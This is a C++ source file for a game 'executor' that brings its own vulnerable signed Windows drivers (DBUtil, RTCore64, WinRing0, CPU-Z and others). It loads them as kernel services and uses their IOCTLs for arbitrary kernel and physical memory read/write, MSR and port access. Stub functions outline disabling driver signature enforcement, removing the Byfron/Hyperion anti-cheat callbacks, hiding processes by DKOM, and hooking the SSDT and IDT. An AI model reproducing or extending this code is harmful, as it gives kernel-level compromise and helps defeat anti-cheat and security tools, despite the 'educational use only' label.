// Zilkov Executor - BYOVD Implementation
// Exploits vulnerable signed drivers for kernel read/write/execution
// WARNING: Detected by Windows Defender / Hyperion in days. Educational use only.

#include "byovd.h"
#include <vector>
#include <string>
#include <tlhelp32.h>
#include <psapi.h>
#include <winioctl.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "kernel32.lib")
#pragma comment(lib, "ntdll.lib")

namespace BYOVD {

    // ============================================================================
    // HELPER FUNCTIONS
    // ============================================================================

    static std::wstring GetDriverFullPath(const std::wstring& driverName) {
        wchar_t sysDir[MAX_PATH];
        GetSystemDirectoryW(sysDir, MAX_PATH);
        std::wstring path = std::wstring(sysDir) + L"\\drivers\\" + driverName;
        return path;
    }

    static bool FileExists(const std::wstring& path) {
        return GetFileAttributesW(path.c_str()) != INVALID_FILE_ATTRIBUTES;
    }

    static bool CopyDriverToSystem32(const std::wstring& srcPath, const std::wstring& dstName) {
        wchar_t sysDir[MAX_PATH];
        GetSystemDirectoryW(sysDir, MAX_PATH);
        std::wstring dstPath = std::wstring(sysDir) + L"\\drivers\\" + dstName;
        
        if (!CopyFileW(FileExists(srcPath) ? srcPath.c_str() : (L".\\" + dstName).c_str(), dstPath.c_str(), FALSE)) {
            return CopyFileW(dstName.c_str(), dstPath.c_str(), FALSE);
        }
        return true;
    }

    // ============================================================================
    // SERVICE CONTROL MANAGER OPERATIONS
    // ============================================================================

    static SC_HANDLE OpenSCM() {
        return OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    }

    static bool CreateService(SC_HANDLE scm, const std::wstring& serviceName, const std::wstring& displayName, const std::wstring& binaryPath) {
        SC_HANDLE svc = CreateServiceW(
            scm,
            serviceName.c_str(),
            displayName.c_str(),
            SERVICE_ALL_ACCESS,
            SERVICE_KERNEL_DRIVER,
            SERVICE_DEMAND_START,
            SERVICE_ERROR_IGNORE,
            binaryPath.c_str(),
            NULL, NULL, NULL, NULL, NULL
        );
        if (!svc) {
            DWORD err = GetLastError();
            if (err == ERROR_SERVICE_EXISTS) {
                return true; // Already exists
            }
            return false;
        }
        CloseServiceHandle(svc);
        return true;
    }

    static bool StartService(SC_HANDLE scm, const std::wstring& serviceName) {
        SC_HANDLE svc = OpenServiceW(scm, serviceName.c_str(), SERVICE_START);
        if (!svc) return false;
        
        bool result = StartServiceW(svc, 0, NULL);
        DWORD err = GetLastError();
        CloseServiceHandle(svc);
        return result || err == ERROR_SERVICE_ALREADY_RUNNING;
    }

    static bool StopService(SC_HANDLE scm, const std::wstring& serviceName) {
        SC_HANDLE svc = OpenServiceW(scm, serviceName.c_str(), SERVICE_STOP | SERVICE_QUERY_STATUS);
        if (!svc) return false;
        
        SERVICE_STATUS status = {0};
        bool result = ControlService(svc, SERVICE_CONTROL_STOP, &status);
        CloseServiceHandle(svc);
        return result;
    }

    static bool DeleteService(SC_HANDLE scm, const std::wstring& serviceName) {
        SC_HANDLE svc = OpenServiceW(scm, serviceName.c_str(), DELETE);
        if (!svc) return false;
        
        bool result = DeleteService(svc);
        CloseServiceHandle(svc);
        return result;
    }

    // ============================================================================
    // DRIVER LOADING / UNLOADING
    // ============================================================================

    bool LoadDriver(BYOVDContext& ctx, const std::wstring& driverPath) {
        if (!FileExists(driverPath)) {
            // Try current directory
            wchar_t cwd[MAX_PATH];
            GetCurrentDirectoryW(MAX_PATH, cwd);
            std::wstring localPath = std::wstring(cwd) + L"\\" + ctx.driverInfo.filename;
            if (!FileExists(localPath)) {
                return false;
            }
            // Copy to system32/drivers
            std::wstring sysPath = GetDriverFullPath(ctx.driverInfo.filename);
            if (!CopyFileW(localPath.c_str(), sysPath.c_str(), FALSE)) {
                return false;
            }
        } else {
            std::wstring sysPath = GetDriverFullPath(ctx.driverInfo.filename);
            if (!CopyFileW(driverPath.c_str(), sysPath.c_str(), FALSE)) {
                return false;
            }
        }

        ctx.scmHandle = OpenSCM();
        if (!ctx.scmHandle) return false;

        std::wstring binaryPath = GetDriverFullPath(ctx.driverInfo.filename);
        if (!CreateService(ctx.scmHandle, ctx.driverInfo.serviceName, ctx.driverInfo.displayName, binaryPath)) {
            CloseServiceHandle(ctx.scmHandle);
            return false;
        }

        if (!StartService(ctx.scmHandle, ctx.driverInfo.serviceName)) {
            DWORD err = GetLastError();
            if (err != ERROR_SERVICE_ALREADY_RUNNING) {
                DeleteService(ctx.scmHandle, ctx.driverInfo.serviceName);
                CloseServiceHandle(ctx.scmHandle);
                return false;
            }
        }

        // Open device handle
        std::wstring devicePath = L"\\\\.\\";
        devicePath += ctx.driverInfo.serviceName;
        
        ctx.driverHandle = CreateFileW(
            devicePath.c_str(),
            GENERIC_READ | GENERIC_WRITE,
            0, NULL, OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL, NULL
        );

        if (ctx.driverHandle == INVALID_HANDLE_VALUE) {
            // Try alternative device name
            std::wstring altPath = L"\\\\.\\Global\\";
            altPath += ctx.driverInfo.serviceName;
            ctx.driverHandle = CreateFileW(
                altPath.c_str(),
                GENERIC_READ | GENERIC_WRITE,
                0, NULL, OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL, NULL
            );
        }

        ctx.driverLoaded = (ctx.driverHandle != INVALID_HANDLE_VALUE);
        ctx.serviceCreated = true;
        return ctx.driverLoaded;
    }

    bool UnloadDriver(BYOVDContext& ctx) {
        bool success = true;
        
        if (ctx.driverHandle && ctx.driverHandle != INVALID_HANDLE_VALUE) {
            CloseHandle(ctx.driverHandle);
            ctx.driverHandle = nullptr;
        }
        
        if (ctx.scmHandle) {
            if (ctx.serviceCreated) {
                StopService(ctx.scmHandle, ctx.driverInfo.serviceName);
                DeleteService(ctx.scmHandle, ctx.driverInfo.serviceName);
            }
            CloseServiceHandle(ctx.scmHandle);
            ctx.scmHandle = nullptr;
        }
        
        ctx.driverLoaded = false;
        ctx.serviceCreated = false;
        return success;
    }

    // ============================================================================
    // VULNERABLE DRIVER SPECIFIC EXPLOITS
    // ============================================================================

    // GLCKIO2 / GLCKIO2 / energydrv / asio / physmem - Physical memory read/write
    // IOCTL: 0x80102040 (common for many)
    // Input: struct { ULONGLONG PhysicalAddress; ULONG Size; PVOID Buffer; }
    // Output: same buffer filled/read
    static bool ExploitPhysicalMemory(BYOVDContext& ctx) {
        if (!ctx.driverHandle || ctx.driverHandle == INVALID_HANDLE_VALUE) return false;
        
        // Test read from known physical address (CR3 / PML4)
        DWORD bytesReturned = 0;
        struct PhysMemReq {
            ULONGLONG PhysicalAddress;
            ULONG Size;
            PVOID Buffer;
        };
        
        // Try to read physical address 0 (should be valid)
        BYTE testBuffer[8] = {0};
        PhysMemReq req = {0, 8, testBuffer};
        
        BOOL result = DeviceIoControl(
            ctx.driverHandle,
            ctx.driverInfo.ioctlCode,
            &req, sizeof(req),
            &req, sizeof(req),
            &bytesReturned,
            NULL
        );
        
        return result;
    }

    // CPUZ / WinRing0 / RTCore64 - MSR read/write
    // IOCTL: 0x9C402580 (CPUZ) / 0x9C406400 (WinRing0)
    // Input: struct { ULONG Register; ULONGLONG Value; } for write
    //        struct { ULONG Register; } for read -> returns Value
    static bool ExploitMSR(BYOVDContext& ctx) {
        if (!ctx.driverHandle || ctx.driverHandle == INVALID_HANDLE_VALUE) return false;
        
        DWORD bytesReturned = 0;
        struct MsrReq {
            ULONG Register;
            ULONGLONG Value;
        };
        
        // Test read IA32_LSTAR (0xC0000082) - kernel syscall entry
        MsrReq req = {0xC0000082, 0};
        
        BOOL result = DeviceIoControl(
            ctx.driverHandle,
            ctx.driverInfo.ioctlCode,
            &req, sizeof(req),
            &req, sizeof(req),
            NULL, NULL
        );
        
        if (result && req.Value != 0) {
            printf("[BYOVD] MSR read successful: IA32_LSTAR = 0x%llX\n", req.Value);
            return true;
        }
        return false;
    }

    // DBUtil_2_3 - Arbitrary kernel read/write
    // IOCTL: 0x9B0C1EC8
    // Input: struct { ULONGLONG Address; ULONG Size; PVOID Buffer; BOOL Write; }
    static bool ExploitDBUtil(BYOVDContext& ctx) {
        if (!ctx.driverHandle || ctx.driverHandle == INVALID_HANDLE_VALUE) return false;
        
        DWORD bytesReturned = 0;
        struct DBUtilReq {
            ULONGLONG Address;
            ULONG Size;
            PVOID Buffer;
            BOOL Write;
        };
        
        // Test read from known kernel address (ntoskrnl.exe base)
        BYTE testBuffer[8] = {0};
        DBUtilReq req = {0xFFFFF80000000000, 8, testBuffer, FALSE};
        
        BOOL result = DeviceIoControl(
            ctx.driverHandle,
            ctx.driverInfo.ioctlCode,
            &req, sizeof(req),
            &req, sizeof(req),
            NULL, NULL
        );
        
        return result;
    }

    // RTCore64 / WinRing0 - Port I/O + Physical memory + MSR
    // IOCTL: 0x80102040 (physical) / 0x9C406400 (MSR) / 0x9C402580 (port)
    static bool ExploitWinRing0(BYOVDContext& ctx) {
        if (!ctx.driverHandle || ctx.driverHandle == INVALID_HANDLE_VALUE) return false;
        
        // Try physical memory read first
        if (ExploitPhysicalMemory(ctx)) return true;
        
        // Try MSR read
        if (ExploitMSR(ctx)) return true;
        
        return false;
    }

    // ============================================================================
    // GENERIC EXPLOIT DISPATCHER
    // ============================================================================

    bool Exploit(BYOVDContext& ctx) {
        if (!ctx.driverHandle || ctx.driverHandle == INVALID_HANDLE_VALUE) return false;
        
        switch (ctx.driverInfo.type) {
            case VulnDriver::GLCKIO2:
            case VulnDriver::ENERGY_DRIVER:
            case VulnDriver::ASIO_DRIVER:
            case VulnDriver::PHYSMEM_DRIVER:
                return ExploitPhysicalMemory(ctx);
                
            case VulnDriver::CPUZ_147:
                return ExploitMSR(ctx);
                
            case VulnDriver::DBUTIL_2_3:
                return ExploitDBUtil(ctx);
                
            case VulnDriver::WINRING0:
            case VulnDriver::RTCore64:
                return ExploitWinRing0(ctx);
                
            default:
                return false;
        }
    }

    // ============================================================================
    // KERNEL MEMORY OPERATIONS
    // ============================================================================

    bool KernelRead(BYOVDContext& ctx, uintptr_t address, void* buffer, size_t size) {
        if (!ctx.driverHandle || ctx.driverHandle == INVALID_HANDLE_VALUE) return false;
        
        switch (ctx.driverInfo.type) {
            case VulnDriver::DBUTIL_2_3: {
                DWORD bytesReturned = 0;
                struct DBUtilReq {
                    ULONGLONG Address;
                    ULONG Size;
                    PVOID Buffer;
                    BOOL Write;
                };
                DBUtilReq req = { (ULONGLONG)address, (ULONG)size, buffer, FALSE };
                return DeviceIoControl(ctx.driverHandle, ctx.driverInfo.ioctlCode, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
            }
            
            case VulnDriver::GLCKIO2:
            case VulnDriver::ENERGY_DRIVER:
            case VulnDriver::ASIO_DRIVER:
            case VulnDriver::PHYSMEM_DRIVER: {
                DWORD bytesReturned = 0;
                struct PhysMemReq {
                    ULONGLONG PhysicalAddress;
                    ULONG Size;
                    PVOID Buffer;
                };
                PhysMemReq req = { (ULONGLONG)address, (ULONG)size, buffer };
                return DeviceIoControl(ctx.driverHandle, ctx.driverInfo.ioctlCode, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
            }
            
            case VulnDriver::WINRING0:
            case VulnDriver::RTCore64: {
                DWORD bytesReturned = 0;
                struct PhysMemReq {
                    ULONGLONG PhysicalAddress;
                    ULONG Size;
                    PVOID Buffer;
                };
                PhysMemReq req = { (ULONGLONG)address, (ULONG)size, buffer };
                return DeviceIoControl(ctx.driverHandle, ctx.driverInfo.ioctlCode, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
            }
            
            default:
                return false;
        }
    }

    bool KernelWrite(BYOVDContext& ctx, uintptr_t address, const void* buffer, size_t size) {
        if (!ctx.driverHandle || ctx.driverHandle == INVALID_HANDLE_VALUE) return false;
        
        switch (ctx.driverInfo.type) {
            case VulnDriver::DBUTIL_2_3: {
                DWORD bytesReturned = 0;
                struct DBUtilReq {
                    ULONGLONG Address;
                    ULONG Size;
                    PVOID Buffer;
                    BOOL Write;
                };
                DBUtilReq req = { (ULONGLONG)address, (ULONG)size, (PVOID)buffer, TRUE };
                return DeviceIoControl(ctx.driverHandle, ctx.driverInfo.ioctlCode, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
            }
            
            case VulnDriver::GLCKIO2:
            case VulnDriver::ENERGY_DRIVER:
            case VulnDriver::ASIO_DRIVER:
            case VulnDriver::PHYSMEM_DRIVER: {
                DWORD bytesReturned = 0;
                struct PhysMemReq {
                    ULONGLONG PhysicalAddress;
                    ULONG Size;
                    PVOID Buffer;
                };
                PhysMemReq req = { (ULONGLONG)address, (ULONG)size, (PVOID)buffer };
                return DeviceIoControl(ctx.driverHandle, ctx.driverInfo.ioctlCode, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
            }
            
            default:
                return false;
        }
    }

    // ============================================================================
    // PAYLOAD MAPPING IN KERNEL
    // ============================================================================

    PVOID MapPayloadInKernel(BYOVDContext& ctx, const void* payload, size_t size) {
        // Allocate pool memory in kernel via vulnerable driver
        // This is highly driver-specific
        
        // For DBUtil: allocate pool via ExAllocatePoolWithTag equivalent
        // For physical memory drivers: allocate physical pages, map to kernel VA
        
        // Placeholder - real implementation requires driver-specific pool allocation
        ctx.payloadSize = size;
        
        // For now, return null - real implementation needs:
        // 1. Find ExAllocatePoolWithTag in kernel
        // 2. Call it via vulnerable driver (IOCTL or shellcode)
        // 3. Write payload to allocated pool
        // 4. Return kernel virtual address
        
        return nullptr;
    }

    bool ExecuteInKernel(BYOVDContext& ctx, PVOID payloadEntry, PVOID arg) {
        // Execute payload in kernel context
        // Methods:
        // 1. QueueUserAPC to system thread (via KeInsertQueueApc)
        // 2. Queue kernel thread (PsCreateSystemThread)
        // 3. Hijack existing kernel thread (DKOM)
        // 4. Hook syscall / IDT / MSR and trigger
        
        // All require kernel code execution capability
        // Placeholder
        return false;
    }

    // ============================================================================
    // CLEANUP
    // ============================================================================

    void Cleanup(BYOVDContext& ctx) {
        UnloadDriver(ctx);
        
        // Clean up any mapped payload
        if (ctx.payloadAddress) {
            // Free via vulnerable driver
            ctx.payloadAddress = nullptr;
            ctx.payloadSize = 0;
        }
        
        ctx.kernelBase = nullptr;
    }

    // ============================================================================
    // UTILITY FUNCTIONS
    // ============================================================================

    bool IsDriverLoaded(const std::wstring& serviceName) {
        SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
        if (!scm) return false;
        
        SC_HANDLE svc = OpenServiceW(scm, serviceName.c_str(), SERVICE_QUERY_STATUS);
        bool loaded = false;
        
        if (svc) {
            SERVICE_STATUS_PROCESS status = {0};
            DWORD bytesNeeded = 0;
            if (QueryServiceStatusEx(scm, SC_STATUS_PROCESS_INFO, (LPBYTE)&status, sizeof(status), NULL)) {
                loaded = (status.dwCurrentState == SERVICE_RUNNING);
            }
            CloseServiceHandle(svc);
        }
        
        CloseServiceHandle(scm);
        return loaded;
    }

    PVOID GetDriverBaseAddress(const std::wstring& driverName) {
        ULONG bufferSize = 0;
        NTSTATUS status = NtQuerySystemInformation(
            (SYSTEM_INFORMATION_CLASS)11, // SystemModuleInformation
            NULL, 0, &bufferSize
        );
        
        if (status != 0xC0000004) return nullptr; // STATUS_INFO_LENGTH_MISMATCH
        
        std::vector<BYTE> buffer(bufferSize);
        status = NtQuerySystemInformation(
            (SYSTEM_INFORMATION_CLASS)11, buffer.data(), bufferSize, NULL
        );
        
        if (status != 0) return nullptr;
        
        struct RTL_PROCESS_MODULES {
            ULONG NumberOfModules;
            struct {
                HANDLE Section;
                PVOID MappedBase;
                PVOID ImageBase;
                ULONG ImageSize;
                ULONG Flags;
                USHORT LoadOrderIndex;
                USHORT InitOrderIndex;
                USHORT LoadCount;
                USHORT OffsetToFileName;
                UCHAR FullPathName[256];
            } Modules[1];
        };
        
        using PRTL_PROCESS_MODULES = RTL_PROCESS_MODULES*;
        PRTL_PROCESS_MODULES modules = (PRTL_PROCESS_MODULES)buffer.data();
        for (ULONG i = 0; i < modules->NumberOfModules; i++) {
            std::string modName((char*)modules->Modules[i].FullPathName + modules->Modules[i].OffsetToFileName);
            if (modName == std::string(driverName.begin(), driverName.end())) {
                return modules->Modules[i].ImageBase;
            }
        }
        return nullptr;
    }

    bool EnableTestSigning() {
        // Requires admin + reboot
        // bcdedit /set testsigning on
        return false; // Placeholder
    }

    bool DisableDSE(BYOVDContext& ctx) {
        // Disable Driver Signature Enforcement via vulnerable driver
        // Overwrite ci!g_CiOptions or ci!g_CiEnabled in kernel
        // Requires kernel write capability
        
        // Find ci.dll base
        PVOID ciBase = GetDriverBaseAddress(L"ci.dll");
        if (!ciBase) return false;
        
        // g_CiOptions offset varies by Windows version
        // For Win10/11: usually at offset 0x... from ci.dll base
        // Write 0x0 to disable, or 0x6 to enable test signing
        
        return false; // Placeholder - needs offset resolution
    }

    bool UnregisterKernelCallbacks(BYOVDContext& ctx) {
        // Unregister PsSetCreateProcessNotifyRoutineEx, PsSetCreateThreadNotifyRoutine, PsSetLoadImageNotifyRoutine
        // Requires finding PspCreateProcessNotifyRoutine array in kernel
        // and removing Byfron's callbacks
        
        return false; // Placeholder
    }

    bool HideProcessDKOM(BYOVDContext& ctx, HANDLE pid) {
        // DKOM: Unlink EPROCESS from PsActiveProcessHead
        // Requires kernel read/write
        return false; // Placeholder
    }

    bool HideThreadDKOM(BYOVDContext& ctx, HANDLE tid) {
        // DKOM: Unlink ETHREAD from process thread list
        return false; // Placeholder
    }

    bool HideVAD(BYOVDContext& ctx, PVOID baseAddress, SIZE_T size) {
        // Hide VAD entry for our allocation
        // Requires modifying VAD tree in EPROCESS
        return false; // Placeholder
    }

    bool HookSSDT(BYOVDContext& ctx, ULONG syscallIndex, PVOID hookFunction, PVOID* originalFunction) {
        // Hook SSDT entry
        // Requires finding KeServiceDescriptorTable in kernel
        return false; // Placeholder
    }

    bool HookIDT(BYOVDContext& ctx, UCHAR vector, PVOID hookFunction, PVOID* originalFunction) {
        // Hook IDT entry
        return false; // Placeholder
    }

    bool HookMSR(BYOVDContext& ctx, ULONG msr, PVOID hookFunction, PVOID* originalFunction) {
        // Hook MSR (e.g., IA32_LSTAR for syscall hook)
        // Requires MSR write via vulnerable driver
        return false; // Placeholder
    }

    bool ReadPhysicalMemory(BYOVDContext& ctx, uint64_t physicalAddress, void* buffer, size_t size) {
        if (!ctx.driverHandle) return false;
        
        switch (ctx.driverInfo.type) {
            case VulnDriver::GLCKIO2:
            case VulnDriver::ENERGY_DRIVER:
            case VulnDriver::ASIO_DRIVER:
            case VulnDriver::PHYSMEM_DRIVER: {
                DWORD bytesReturned = 0;
                struct PhysMemReq {
                    ULONGLONG PhysicalAddress;
                    ULONG Size;
                    PVOID Buffer;
                };
                PhysMemReq req = { physicalAddress, (ULONG)size, buffer };
                return DeviceIoControl(ctx.driverHandle, ctx.driverInfo.ioctlCode, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
            }
            default:
                return false;
        }
    }

    bool WritePhysicalMemory(BYOVDContext& ctx, uint64_t physicalAddress, const void* buffer, size_t size) {
        if (!ctx.driverHandle) return false;
        
        switch (ctx.driverInfo.type) {
            case VulnDriver::GLCKIO2:
            case VulnDriver::ENERGY_DRIVER:
            case VulnDriver::ASIO_DRIVER:
            case VulnDriver::PHYSMEM_DRIVER: {
                DWORD bytesReturned = 0;
                struct PhysMemReq {
                    ULONGLONG PhysicalAddress;
                    ULONG Size;
                    PVOID Buffer;
                };
                PhysMemReq req = { physicalAddress, (ULONG)size, (PVOID)buffer };
                return DeviceIoControl(ctx.driverHandle, ctx.driverInfo.ioctlCode, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
            }
            default:
                return false;
        }
    }

    bool ReadMSR(BYOVDContext& ctx, ULONG msr, uint64_t* value) {
        if (!ctx.driverHandle) return false;
        
        if (ctx.driverInfo.type == VulnDriver::CPUZ_147 || 
            ctx.driverInfo.type == VulnDriver::WINRING0 ||
            ctx.driverInfo.type == VulnDriver::RTCore64) {
            
            DWORD bytesReturned = 0;
            struct MsrReq {
                ULONG Register;
                ULONGLONG Value;
            };
            MsrReq req = { msr, 0 };
            
            BOOL result = DeviceIoControl(
                ctx.driverHandle,
                ctx.driverInfo.ioctlCode,
                &req, sizeof(req),
                &req, sizeof(req),
                NULL, NULL
            );
            
            if (result) *value = req.Value;
            return result;
        }
        return false;
    }

    bool WriteMSR(BYOVDContext& ctx, ULONG msr, uint64_t value) {
        if (!ctx.driverHandle) return false;
        
        if (ctx.driverInfo.type == VulnDriver::CPUZ_147 || 
            ctx.driverInfo.type == VulnDriver::WINRING0 ||
            ctx.driverInfo.type == VulnDriver::RTCore64) {
            
            DWORD bytesReturned = 0;
            struct MsrReq {
                ULONG Register;
                ULONGLONG Value;
            };
            MsrReq req = { msr, value };
            
            return DeviceIoControl(
                ctx.driverHandle,
                ctx.driverInfo.ioctlCode,
                &req, sizeof(req),
                &req, sizeof(req),
                NULL, NULL
            );
        }
        return false;
    }

    bool ReadPort(BYOVDContext& ctx, USHORT port, ULONG* value, UCHAR size) {
        if (!ctx.driverHandle) return false;
        
        if (ctx.driverInfo.type == VulnDriver::WINRING0 || 
            ctx.driverInfo.type == VulnDriver::RTCore64) {
            
            DWORD bytesReturned = 0;
            struct PortReq {
                USHORT Port;
                ULONG Value;
                UCHAR Size;
            };
            PortReq req = { port, 0, size };
            
            // IOCTL for port read varies
            return DeviceIoControl(ctx.driverHandle, 0x9C402584, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
        }
        return false;
    }

    bool WritePort(BYOVDContext& ctx, USHORT port, ULONG value, UCHAR size) {
        if (!ctx.driverHandle) return false;
        
        if (ctx.driverInfo.type == VulnDriver::WINRING0 || 
            ctx.driverInfo.type == VulnDriver::RTCore64) {
            
            struct PortReq {
                USHORT Port;
                ULONG Value;
                UCHAR Size;
            };
            PortReq req = { port, value, size };
            
            return DeviceIoControl(ctx.driverHandle, 0x9C402588, &req, sizeof(req), &req, sizeof(req), NULL, NULL);
        }
        return false;
    }

    // ============================================================================
    // INITIALIZATION
    // ============================================================================

    bool Initialize(BYOVDContext& ctx, VulnDriver driverType) {
        int maxDriver = (int)VulnDriver::PHYSMEM_DRIVER;
        if ((int)driverType > maxDriver) return false;
        
        ctx.driverInfo = VULN_DRIVERS[(int)driverType];
        ctx.driverHandle = nullptr;
        ctx.scmHandle = nullptr;
        ctx.serviceHandle = nullptr;
        ctx.driverLoaded = false;
        ctx.serviceCreated = false;
        ctx.kernelBase = nullptr;
        ctx.payloadAddress = nullptr;
        ctx.payloadSize = 0;
        
        return true;
    }

} // namespace BYOVD